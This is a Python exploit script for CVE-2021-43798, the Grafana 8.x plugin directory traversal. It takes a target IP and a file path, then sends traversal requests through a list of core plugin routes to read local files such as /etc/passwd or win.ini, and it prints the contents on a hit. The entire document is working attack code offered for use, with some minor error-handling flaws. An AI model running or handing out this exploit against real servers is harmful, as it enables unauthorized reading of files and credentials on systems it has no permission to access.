#!/usr/bin/env python3
# Exploit Title: CVE-2021-43798 Grafana 8.3.0 Plugins Directory Traversial
# Date: 23/12/2026
# Exploit Author: sideswipe
# Vendor Homepage: https://grafana.com/
# Vulnerability Details: https://github.com/advisories/GHSA-8pjx-jj86-j47p
# Version: V8.0.0-beta1 through V8.3.0
# Description: Grafana versions 8.0.0-beta1 through 8.3.0 are vulnerable to directory traversal through their plugins, allowing access to local files.
# CVE: CVE-2021-43798
# Tested on: Debian GNU/Linux 12 (bookworm)
# References: https://github.com/advisories/GHSA-8pjx-jj86-j47p

import http.client
import sys
import argparse

def main():
	plugins = [                           # core plugins; route only resolves if installed
    "alertlist", "annolist", "barchart", "bargauge", "candlestick", "cloudwatch",
    "dashlist", "elasticsearch", "gauge", "geomap", "gettingstarted",
    "grafana-azure-monitor-datasource", "graph", "heatmap", "histogram",
    "influxdb", "jaeger", "logs", "loki", "mssql", "mysql", "news", "nodeGraph",
    "opentsdb", "piechart", "pluginlist", "postgres", "prometheus", "stackdriver",
    "stat", "state-timeline", "status-history", "table", "table-old", "tempo",
    "testdata", "text", "timeseries", "welcome", "zipkin",
	]

	parser = argparse.ArgumentParser(description="CVE-2021-43798 Grafana Plugins Directory Traversial Exploit", usage="PROGRAM [TARGET_IP] [TARGET_FILE]")
	parser.add_argument("target_ip", help="Target IP Address")
	parser.add_argument("target_file", help="File to View on Target (/etc/passwd, \"C:\\Windows\\win.ini\", ...)")
	parser.add_argument("-p", "--port", type=int, default=80, help="Target Port")
	parser.add_argument("-v", "--verbose", action="store_true", help="Show Target File contents automatically")
	parser.add_argument("-w", "--wordlist", help="Set a Custom list of Plugins to Try")
	parser.add_argument("-t", "--timeout", type=int, default=10, help="Set a Custom Timeout for Requests(Default is 10s)")
	parser.add_argument("-W", "--windows", action="store_true", help="Target OS is Windows")
	args = parser.parse_args()

	if(args.wordlist != None):
		try:
			with open(args.wordlist, "r", encoding="utf-8") as f:
				plugins = [line.strip() for line in f]
		except Exception:
			print("The Wordlist supplied is invalid")
			raise SystemExit(1)

	if "C:\\" in args.target_file and not args.windows:
		print("When targeting a Windows Grafana instance please use options -W to fetch File from the local Windows filesystem")
		raise SystemExit(1)

	HOST, PORT, TARGET, TIMEOUT, WINDOWS, DEPTH = args.target_ip, args.port, args.target_file, args.timeout, args.windows, 13

	def probe(path):
		c = http.client.HTTPConnection(HOST, PORT, timeout=TIMEOUT)
		try:
			c.request("GET", path, headers={
					"User-Agent" : "Mozilla/5.0",
					"Accept" : "*/*",
					"Connection" : "close"
				})
			r = c.getresponse()
			body = r.read().decode("utf-8", "replace")
			return r.status, body
		except Exception as exc:
			print("Something went wrong during the Request")
		finally:
			c.close()

	def classify(status, body):
		if status == 200 and body.strip() != "":
			return "HIT"
		elif status != 200:
			return "FAIL"


	print("TARGET : "+HOST+"(" + ("Windows" if WINDOWS else "UNIX") + ") on port "+ str(PORT) +" --> "+TARGET)
	for plugin in plugins:
		sep = "../"
		if WINDOWS:
			sep = "..\\"
		path = f"/public/plugins/{plugin}/" + sep*DEPTH + (TARGET[2:] if WINDOWS else TARGET)
		status, body = probe(path)
		print(f"{classify(status, body)} - {path}")
		if classify(status, body) == "HIT" and args.verbose:
			print(body)

if __name__ == "__main__":
	try:
		main()
	except KeyboardInterrupt:
		print("\n[!] Interrupted by user. Exiting...", file=sys.stderr)
		sys.exit(0)